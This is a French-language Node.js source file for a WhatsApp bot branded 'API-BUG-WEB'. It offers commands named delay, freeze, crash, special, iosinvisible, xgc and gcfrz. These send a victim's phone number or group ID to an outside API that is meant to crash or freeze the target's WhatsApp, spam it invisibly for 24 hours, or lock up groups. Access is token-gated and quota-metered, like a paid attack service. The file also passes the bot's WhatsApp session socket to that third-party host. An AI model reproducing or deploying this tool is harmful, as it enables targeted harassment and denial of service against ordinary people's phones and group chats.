const {
  default: makeWASocket,
  useMultiFileAuthState,
  fetchLatestBaileysVersion,
  makeCacheableSignalKeyStore,
  Browsers,
} = require('@whiskeysockets/baileys');

const pino = require('pino');
const fs = require('fs');
const path = require('path');
const axios = require('axios');

// ─────────────────────────────────────────────────────────────────────────────
//  CONFIGURATION
// ─────────────────────────────────────────────────────────────────────────────
const SESSIONS_DIR = path.join(__dirname, 'sessions');
const API_URL = process.env.API_URL || 'https://api.web.togehost.online';
const API_TOKEN = process.env.API_TOKEN || null;
const PREFIX = process.env.PREFIX || '.';
const OWNER_NUMBER = process.env.OWNER_NUMBER || '33745936106';
const ADMINS = process.env.ADMINS ? process.env.ADMINS.split(',') : [OWNER_NUMBER];

// Couleurs console
const colors = {
  reset: '\x1b[0m',
  bright: '\x1b[1m',
  dim: '\x1b[2m',
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  magenta: '\x1b[35m',
  cyan: '\x1b[36m',
  white: '\x1b[37m',
  gray: '\x1b[90m',
};

function log(color, ...args) {
  console.log(color, ...args, colors.reset);
}

// Création du dossier de sessions
if (!fs.existsSync(SESSIONS_DIR)) {
  fs.mkdirSync(SESSIONS_DIR, { recursive: true });
}

// ─────────────────────────────────────────────────────────────────────────────
//  CLIENT API POUR BUG-WEB
// ─────────────────────────────────────────────────────────────────────────────
class BugWebClient {
  constructor(baseUrl, token = null) {
    this.baseUrl = baseUrl;
    this.token = token;
    this.sock = null;
    this.connected = false;
  }

  get headers() {
    return {
      'Content-Type': 'application/json',
      ...(this.token ? { 'x-api-token': this.token } : {}),
    };
  }

  async health() {
    const { data } = await axios.get(`${this.baseUrl}/health`);
    return data;
  }

  async generateToken(label = null, owner = null) {
    const { data } = await axios.post(`${this.baseUrl}/v1/token/generate`, {
      label: label || 'Bot-Token',
      owner_name: owner || 'Utilisateur Bot',
    });
    return data;
  }

  async status() {
    if (!this.token) throw new Error('Aucun token défini');
    const { data } = await axios.get(`${this.baseUrl}/v1/status`, {
      headers: this.headers,
    });
    return data;
  }

  async history(limit = 50, offset = 0) {
    if (!this.token) throw new Error('Aucun token défini');
    const { data } = await axios.get(`${this.baseUrl}/v1/history?limit=${limit}&offset=${offset}`, {
      headers: this.headers,
    });
    return data;
  }

  async listCommands() {
    const { data } = await axios.get(`${this.baseUrl}/v1/commands`);
    return data;
  }

  async execCommand(commandType, params = {}) {
    if (!this.token) throw new Error('Aucun token défini');
    if (!this.sock) throw new Error('Aucun socket WhatsApp connecté.');

    const payload = {
      type: commandType,
      sock: this.sock,
      ...params,
    };

    const { data } = await axios.post(`${this.baseUrl}/v1/command`, payload, {
      headers: this.headers,
    });
    return data;
  }

  setSocket(sock) {
    this.sock = sock;
    this.connected = true;
  }
}

// ─────────────────────────────────────────────────────────────────────────────
//  BOT PRINCIPAL
// ─────────────────────────────────────────────────────────────────────────────
class WhatsAppBot {
  constructor() {
    this.sock = null;
    this.isConnected = false;
    this.userId = null;
    this.commands = new Map();
    this.cooldowns = new Map();
    this.apiClient = null;
    this.pairingCode = null;
    
    // Initialiser les commandes
    this.initCommands();
  }

  // ─── Initialisation des commandes ─────────────────────────────────────
  initCommands() {
    // ── Commande: help ──────────────────────────────────────────────────
    this.commands.set('help', {
      description: 'Affiche l\'aide des commandes',
      usage: `${PREFIX}help [commande]`,
      category: 'info',
      execute: async (bot, msg, args) => {
        if (args.length > 0) {
          const cmd = bot.commands.get(args[0]);
          if (cmd) {
            return `📋 *${args[0]}*\n${cmd.description}\n\nUsage: ${cmd.usage}\nCatégorie: ${cmd.category}`;
          }
          return `❌ Commande "${args[0]}" introuvable.`;
        }

        const categories = new Map();
        for (const [name, cmd] of bot.commands) {
          if (!categories.has(cmd.category)) {
            categories.set(cmd.category, []);
          }
          categories.get(cmd.category).push(name);
        }

        let text = `𝙰𝙿𝙸-𝙱𝚄𝙶-𝚆𝙴𝙱\n\n`;
        for (const [category, cmds] of categories) {
          text += `*${category.toUpperCase()}*\n`;
          text += cmds.map(c => `  ${PREFIX}${c}`).join('\n');
          text += '\n\n';
        }
        text += `📱 Utilisez ${PREFIX}help <commande> pour plus de détails.`;
        return text;
      }
    });

    // ── Commande: ping ──────────────────────────────────────────────────
    this.commands.set('ping', {
      description: 'Vérifie la latence du bot',
      usage: `${PREFIX}ping`,
      category: 'info',
      execute: async (bot, msg, args) => {
        const start = Date.now();
        await bot.sock.sendPresenceUpdate('composing', msg.key.remoteJid);
        const latency = Date.now() - start;
        return `🏓 Pong! Latence: ${latency}ms`;
      }
    });

    // ── Commande: status ────────────────────────────────────────────────
    this.commands.set('status', {
      description: 'Affiche le statut du bot',
      usage: `${PREFIX}status`,
      category: 'info',
      execute: async (bot, msg, args) => {
        const uptime = process.uptime();
        const hours = Math.floor(uptime / 3600);
        const minutes = Math.floor((uptime % 3600) / 60);
        const seconds = Math.floor(uptime % 60);

        return `📊 *Statut du Bot*
        
🟢 Connecté: ${bot.isConnected ? '✅' : '❌'}
📱 JID: ${bot.userId || 'Inconnu'}
⏰ Uptime: ${hours}h ${minutes}m ${seconds}s
📋 Commandes: ${bot.commands.size}
🔑 Token: ${bot.apiClient?.token ? '✅ Configuré' : '❌ Non configuré'}
📡 API: ${API_URL}`;
      }
    });

    // ── Commandes de bug ────────────────────────────────────────────────

    // Commande: delay
    this.commands.set('delay', {
      description: 'Bug Delay - Envoie des messages de bug à un numéro',
      usage: `${PREFIX}delay <numéro>`,
      category: 'bugs',
      needNumber: true,
      execute: async (bot, msg, args) => {
        const number = bot.extractNumber(args);
        if (!number) return '❌ Numéro invalide. Format: 241XXXXXXXXX';
        if (!bot.apiClient?.token) return '❌ Token API non configuré. Utilisez .set-token <token>';
        
        const result = await bot.apiClient.execCommand('delay', { number });
        return `✅ *Delay* exécuté sur ${number}\n📊 Quota: ${result.quota.remaining}/${result.quota.limit}`;
      }
    });

    // Commande: freeze
    this.commands.set('freeze', {
      description: 'Bug Freeze - Fige le téléphone cible',
      usage: `${PREFIX}freeze <numéro>`,
      category: 'bugs',
      needNumber: true,
      execute: async (bot, msg, args) => {
        const number = bot.extractNumber(args);
        if (!number) return '❌ Numéro invalide. Format: 241XXXXXXXXX';
        if (!bot.apiClient?.token) return '❌ Token API non configuré. Utilisez .set-token <token>';
        
        const result = await bot.apiClient.execCommand('freeze', { number });
        return `✅ *Freeze* exécuté sur ${number}\n📊 Quota: ${result.quota.remaining}/${result.quota.limit}`;
      }
    });

    // Commande: crash
    this.commands.set('crash', {
      description: 'Bug Crash - Fait crasher WhatsApp cible',
      usage: `${PREFIX}crash <numéro>`,
      category: 'bugs',
      needNumber: true,
      execute: async (bot, msg, args) => {
        const number = bot.extractNumber(args);
        if (!number) return '❌ Numéro invalide. Format: 241XXXXXXXXX';
        if (!bot.apiClient?.token) return '❌ Token API non configuré. Utilisez .set-token <token>';
        
        const result = await bot.apiClient.execCommand('crash', { number });
        return `✅ *Crash* exécuté sur ${number}\n📊 Quota: ${result.quota.remaining}/${result.quota.limit}`;
      }
    });

    // Commande: special
    this.commands.set('special', {
      description: 'Bug Special - Combinaison de bugs avancés',
      usage: `${PREFIX}special <numéro>`,
      category: 'bugs',
      needNumber: true,
      execute: async (bot, msg, args) => {
        const number = bot.extractNumber(args);
        if (!number) return '❌ Numéro invalide. Format: 241XXXXXXXXX';
        if (!bot.apiClient?.token) return '❌ Token API non configuré. Utilisez .set-token <token>';
        
        const result = await bot.apiClient.execCommand('special', { number });
        return `✅ *Special* exécuté sur ${number}\n📊 Quota: ${result.quota.remaining}/${result.quota.limit}`;
      }
    });

    // Commande: iosinvisible
    this.commands.set('iosinvisible', {
      description: 'Bug iOS Invisible - 24h de spam invisible',
      usage: `${PREFIX}iosinvisible <numéro>`,
      category: 'bugs',
      needNumber: true,
      execute: async (bot, msg, args) => {
        const number = bot.extractNumber(args);
        if (!number) return '❌ Numéro invalide. Format: 241XXXXXXXXX';
        if (!bot.apiClient?.token) return '❌ Token API non configuré. Utilisez .set-token <token>';
        
        const result = await bot.apiClient.execCommand('iosinvisible', { number });
        return `✅ *iOS Invisible* lancé sur ${number}\n⏳ Durée: 24h\n📊 Quota: ${result.quota.remaining}/${result.quota.limit}`;
      }
    });

    // Commande: xgc (groupe)
    this.commands.set('xgc', {
      description: 'Bug XGC - Fige un groupe pendant 1h',
      usage: `${PREFIX}xgc <groupJid>`,
      category: 'bugs',
      needGroup: true,
      execute: async (bot, msg, args) => {
        const groupJid = bot.extractGroupJid(args) || msg.key.remoteJid;
        if (!groupJid || !groupJid.endsWith('@g.us')) return '❌ JID de groupe invalide.';
        if (!bot.apiClient?.token) return '❌ Token API non configuré. Utilisez .set-token <token>';
        
        const result = await bot.apiClient.execCommand('xgc', { groupJid });
        return `✅ *XGC* lancé sur le groupe\n⏳ Durée: 1h\n📊 Quota: ${result.quota.remaining}/${result.quota.limit}`;
      }
    });

    // Commande: gcfrz (groupe)
    this.commands.set('gcfrz', {
      description: 'Bug GcFrz - Gel avancé de groupe',
      usage: `${PREFIX}gcfrz <groupJid> [repeat]`,
      category: 'bugs',
      needGroup: true,
      execute: async (bot, msg, args) => {
        const groupJid = bot.extractGroupJid(args) || msg.key.remoteJid;
        if (!groupJid || !groupJid.endsWith('@g.us')) return '❌ JID de groupe invalide.';
        const repeat = parseInt(args.find(a => !isNaN(a))) || 30;
        if (!bot.apiClient?.token) return '❌ Token API non configuré. Utilisez .set-token <token>';
        
        const result = await bot.apiClient.execCommand('gcfrz', { groupJid, repeat });
        return `✅ *GcFrz* lancé sur le groupe\n🔄 Repeat: ${repeat}\n📊 Quota: ${result.quota.remaining}/${result.quota.limit}`;
      }
    });

    // ── Commandes admin ──────────────────────────────────────────────────

    // Commande: token
    this.commands.set('token', {
      description: 'Génère un token API',
      usage: `${PREFIX}token <label> <owner>`,
      category: 'admin',
      adminOnly: true,
      execute: async (bot, msg, args) => {
        const label = args[0] || 'Bot-Token';
        const owner = args[1] || msg.pushName || 'Unknown';
        if (!bot.apiClient) return '❌ API non configurée.';
        
        const result = await bot.apiClient.generateToken(label, owner);
        return `🔑 *Token généré avec succès!*\n\nToken: \`${result.token}\`\nLabel: ${label}\nPropriétaire: ${owner}\nLimite: ${result.daily_limit}/jour\nExpire: ${result.expires_at || 'Jamais'}`;
      }
    });

    // Commande: set-token
    this.commands.set('set-token', {
      description: 'Définit le token API',
      usage: `${PREFIX}set-token <token>`,
      category: 'admin',
      adminOnly: true,
      execute: async (bot, msg, args) => {
        const token = args[0];
        if (!token) return '❌ Token requis.';
        bot.apiClient.token = token;
        // Sauvegarder le token
        const tokenFile = path.join(SESSIONS_DIR, 'api_token.txt');
        fs.writeFileSync(tokenFile, token);
        return '✅ Token API mis à jour avec succès!';
      }
    });

    // Commande: bot-status
    this.commands.set('bot-status', {
      description: 'Affiche le statut du bot',
      usage: `${PREFIX}bot-status`,
      category: 'admin',
      adminOnly: true,
      execute: async (bot, msg, args) => {
        const stats = {
          'Connecté': bot.isConnected ? '✅' : '❌',
          'JID': bot.userId || 'Inconnu',
          'Commandes': bot.commands.size,
          'API URL': API_URL,
          'Token configuré': bot.apiClient?.token ? '✅' : '❌',
          'Uptime': `${Math.floor(process.uptime() / 3600)}h ${Math.floor((process.uptime() % 3600) / 60)}m`
        };

        let text = '📊 *Statut du Bot*\n\n';
        for (const [key, value] of Object.entries(stats)) {
          text += `*${key}*: ${value}\n`;
        }
        return text;
      }
    });

    // Commande: restart
    this.commands.set('restart', {
      description: 'Redémarre le bot',
      usage: `${PREFIX}restart`,
      category: 'admin',
      adminOnly: true,
      execute: async (bot, msg, args) => {
        setTimeout(() => {
          process.exit(0);
        }, 2000);
        return '🔄 Redémarrage du bot dans 2 secondes...';
      }
    });

    // Commande: pair (génère un code de jumelage)
    this.commands.set('pair', {
      description: 'Génère un code de jumelage WhatsApp',
      usage: `${PREFIX}pair <numéro>`,
      category: 'admin',
      adminOnly: true,
      execute: async (bot, msg, args) => {
        const number = bot.extractNumber(args);
        if (!number) return '❌ Numéro invalide. Format: 241XXXXXXXXX';
        
        try {
          const code = await bot.sock.requestPairingCode(number);
          const formatted = code.match(/.{1,4}/g)?.join('-') || code;
          return `📲 *Code de jumelage*\n\nCode: \`${formatted}\`\n\n📱 WhatsApp → Paramètres → Appareils connectés → Connecter un appareil\n⏳ Valable 2 minutes.`;
        } catch (err) {
          return `❌ Erreur: ${err.message}`;
        }
      }
    });
  }

  // ─── Extracteurs ──────────────────────────────────────────────────────
  extractNumber(args) {
    const arg = args.find(a => /^\d{8,15}$/.test(a.replace(/\D/g, '')));
    if (arg) return arg.replace(/\D/g, '');
    const fullText = args.join(' ');
    const match = fullText.match(/\d{8,15}/);
    return match ? match[0] : null;
  }

  extractGroupJid(args) {
    const arg = args.find(a => a.includes('@g.us'));
    if (arg) return arg;
    const match = args.join(' ').match(/\d{15,20}@g\.us/);
    return match ? match[0] : null;
  }

  // ─── Vérification admin ──────────────────────────────────────────────
  isAdmin(jid) {
    const number = jid.split('@')[0];
    return ADMINS.includes(number) || ADMINS.includes(jid);
  }

  // ─── Gestion du cooldown ─────────────────────────────────────────────
  checkCooldown(userJid, command, ms = 5000) {
    const key = `${userJid}:${command}`;
    const last = this.cooldowns.get(key);
    const now = Date.now();
    if (last && now - last < ms) {
      const remaining = Math.ceil((ms - (now - last)) / 1000);
      return remaining;
    }
    this.cooldowns.set(key, now);
    return 0;
  }

  // ─── Traitement des messages ─────────────────────────────────────────
  async handleMessage(msg) {
    try {
      if (!msg.message || !msg.message.conversation && !msg.message.extendedTextMessage) {
        return;
      }

      let text = '';
      if (msg.message.conversation) {
        text = msg.message.conversation;
      } else if (msg.message.extendedTextMessage) {
        text = msg.message.extendedTextMessage.text;
      }

      if (!text || !text.startsWith(PREFIX)) return;

      const args = text.slice(PREFIX.length).trim().split(/\s+/);
      const commandName = args.shift().toLowerCase();

      const command = this.commands.get(commandName);
      if (!command) {
        await this.sendMessage(msg.key.remoteJid, `❌ Commande "${commandName}" inconnue. Utilisez ${PREFIX}help.`);
        return;
      }

      if (command.adminOnly && !this.isAdmin(msg.key.participant || msg.key.remoteJid)) {
        await this.sendMessage(msg.key.remoteJid, '❌ Vous n\'êtes pas autorisé à utiliser cette commande.');
        return;
      }

      const cooldown = this.checkCooldown(msg.key.participant || msg.key.remoteJid, commandName);
      if (cooldown > 0) {
        await this.sendMessage(msg.key.remoteJid, `⏳ Attendez ${cooldown}s avant de réutiliser cette commande.`);
        return;
      }

      const result = await command.execute(this, msg, args);
      if (result) {
        await this.sendMessage(msg.key.remoteJid, result);
      }

    } catch (error) {
      console.error('Erreur dans handleMessage:', error);
      await this.sendMessage(msg.key.remoteJid, `❌ Erreur: ${error.message}`);
    }
  }

  // ─── Envoyer un message ──────────────────────────────────────────────
  async sendMessage(to, text) {
    try {
      await this.sock.sendMessage(to, { text });
    } catch (error) {
      console.error('Erreur envoi message:', error);
    }
  }

  // ─── Connexion WhatsApp avec Pair Code ──────────────────────────────
  async connect(phoneNumber = null) {
    log(colors.cyan, '🔌 Connexion à WhatsApp...');

    // Charger l'API token sauvegardé
    const tokenFile = path.join(SESSIONS_DIR, 'api_token.txt');
    let savedToken = null;
    if (fs.existsSync(tokenFile)) {
      savedToken = fs.readFileSync(tokenFile, 'utf8').trim();
    }

    // Initialiser l'API client
    this.apiClient = new BugWebClient(API_URL, savedToken || API_TOKEN);

    // Charger l'état d'authentification
    const { state, saveCreds } = await useMultiFileAuthState(SESSIONS_DIR);
    const { version } = await fetchLatestBaileysVersion();

    // Vérifier si une session existe déjà
    const hasExistingSession = !!state.creds?.registered;

    // Créer le socket
    this.sock = makeWASocket({
      version,
      auth: {
        creds: state.creds,
        keys: makeCacheableSignalKeyStore(state.keys, pino({ level: 'silent' })),
      },
      logger: pino({ level: 'silent' }),
      printQRInTerminal: false,
      browser: Browsers.ubuntu('Chrome'),
      markOnlineOnConnect: true,
      syncFullHistory: false,
      generateHighQualityLinkPreview: false,
    });

    // Sauvegarde des credentials
    this.sock.ev.on('creds.update', saveCreds);

    // Événements de connexion
    this.sock.ev.on('connection.update', async (update) => {
      const { connection, lastDisconnect } = update;

      if (connection === 'open') {
        this.isConnected = true;
        this.userId = this.sock.user?.id;
        this.apiClient.setSocket(this.sock);
        
        log(colors.green, `✅ Connecté !`);
        log(colors.green, `📱 JID: ${this.userId}`);
        log(colors.blue, `👤 Nom: ${this.sock.user?.name || 'Inconnu'}`);
        log(colors.blue, `📋 Commandes: ${this.commands.size}`);
      }

      if (connection === 'close') {
        this.isConnected = false;
        const error = lastDisconnect?.error;
        log(colors.red, `❌ Déconnecté: ${error?.message || 'Inconnu'}`);
        
        if (error) {
          log(colors.yellow, '🔄 Tentative de reconnexion dans 5s...');
          setTimeout(() => this.connect(), 5000);
        }
      }
    });

    // Gestion des messages entrants
    this.sock.ev.on('messages.upsert', async (m) => {
      const msg = m.messages[0];
      if (!msg.key.fromMe && msg.message) {
        await this.handleMessage(msg);
      }
    });

    // Générer le code de jumelage si un numéro est fourni et pas de session
    if (phoneNumber && !hasExistingSession) {
      log(colors.yellow, `📱 Génération du code de jumelage pour ${phoneNumber}...`);
      
      setTimeout(async () => {
        try {
          const code = await this.sock.requestPairingCode(phoneNumber);
          const formatted = code.match(/.{1,4}/g)?.join('-') || code;
          this.pairingCode = formatted;
          
          log(colors.green, `\n📲 CODE DE JUMELAGE: ${formatted}`);
          log(colors.gray, '   WhatsApp → Paramètres → Appareils connectés → Connecter un appareil');
          log(colors.gray, '   Entrez ce code pour associer votre session.\n');
        } catch (err) {
          log(colors.red, `❌ Erreur de jumelage: ${err.message}`);
        }
      }, 2000);
    } else if (!hasExistingSession) {
      log(colors.yellow, '⚠️  Aucune session trouvée. Utilisez --pair <numéro> pour générer un code.');
      log(colors.gray, '   Exemple: node client.js --pair 241XXXXXXXXX');
    }

    // Démarrer la présence en ligne
    setInterval(async () => {
      if (this.isConnected) {
        await this.sock.sendPresenceUpdate('available');
      }
    }, 60000);

    // Attendre la connexion
    return new Promise((resolve) => {
      const check = setInterval(() => {
        if (this.isConnected) {
          clearInterval(check);
          resolve(true);
        }
      }, 1000);
    });
  }
}

// ─────────────────────────────────────────────────────────────────────────────
//  LANCEMENT DU BOT
// ─────────────────────────────────────────────────────────────────────────────
async function main() {
  console.log(`
${colors.cyan}╔══════════════════════════════════════════════════════════════════╗
║   𝙰𝙿𝙸-𝙱𝚄𝙶-𝚆𝙴𝙱                                   ║
║  Bot WhatsApp avec commandes de bug intégrées                          ║
║  API: ${API_URL}                                                         ║
╚══════════════════════════════════════════════════════════════════╝${colors.reset}
  `);

  // Analyse des arguments
  const args = process.argv.slice(2);
  let pairNumber = null;

  for (let i = 0; i < args.length; i++) {
    if (args[i] === '--pair' && args[i + 1]) {
      pairNumber = args[i + 1].replace(/\D/g, '');
      i++;
    }
  }

  const credsPath = path.join(SESSIONS_DIR, 'creds.json');
  const hasSession = fs.existsSync(credsPath);

  if (!hasSession && !pairNumber) {
    log(colors.yellow, '⚠️  Aucune session trouvée.');
    log(colors.gray, '📱 Utilisez --pair <numéro> pour générer un code de jumelage.');
    log(colors.gray, '   Exemple: node client.js --pair 241XXXXXXXXX\n');
    log(colors.gray, '📱 Ou scannerez le QR Code qui va s\'afficher.');
  }

  const bot = new WhatsAppBot();

  // Gestion des signaux
  process.on('SIGINT', async () => {
    log(colors.yellow, '\n👋 Arrêt du bot...');
    if (bot.sock) {
      await bot.sock.end();
    }
    process.exit(0);
  });

  process.on('uncaughtException', (err) => {
    log(colors.red, `💥 Uncaught Exception: ${err.message}`);
    console.error(err);
  });

  process.on('unhandledRejection', (reason) => {
    log(colors.red, `💥 Unhandled Rejection: ${String(reason)}`);
  });

  // Démarrer le bot
  await bot.connect(pairNumber);

  if (bot.isConnected) {
    log(colors.green, '\n✅ Bot démarré avec succès!');
    log(colors.blue, `📱 Utilisez ${PREFIX}help pour voir les commandes.`);
    log(colors.gray, '⏳ En attente de messages...');
  }

  // Garder le bot actif
  await new Promise(() => {});
}

// ─────────────────────────────────────────────────────────────────────────────
//  EXPORT
// ─────────────────────────────────────────────────────────────────────────────
module.exports = { WhatsAppBot, BugWebClient };

// Lancer le bot si exécuté directement
if (require.main === module) {
  main().catch(err => {
    console.error('Erreur fatale:', err);
    process.exit(1);
  });
}
